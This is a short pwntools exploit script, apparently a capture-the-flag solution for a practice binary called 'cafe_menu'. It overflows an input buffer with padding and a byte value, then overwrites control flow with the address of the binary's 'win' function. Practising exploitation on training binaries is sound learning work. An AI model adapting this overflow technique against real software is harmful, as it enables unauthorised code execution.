#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF('./cafe_menu', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis","--"]

p = process(elf.path)

#gdb.attach(p)

p.recvuntil(b"(send 0xff to finish):\n")
payload = flat(
    b"A"*48,
    p8(0x47),
    p64(elf.sym["win"]),
    0xff
)

log.info("Win address: " + hex(elf.sym["win"]))

p.send(payload)

p.interactive()
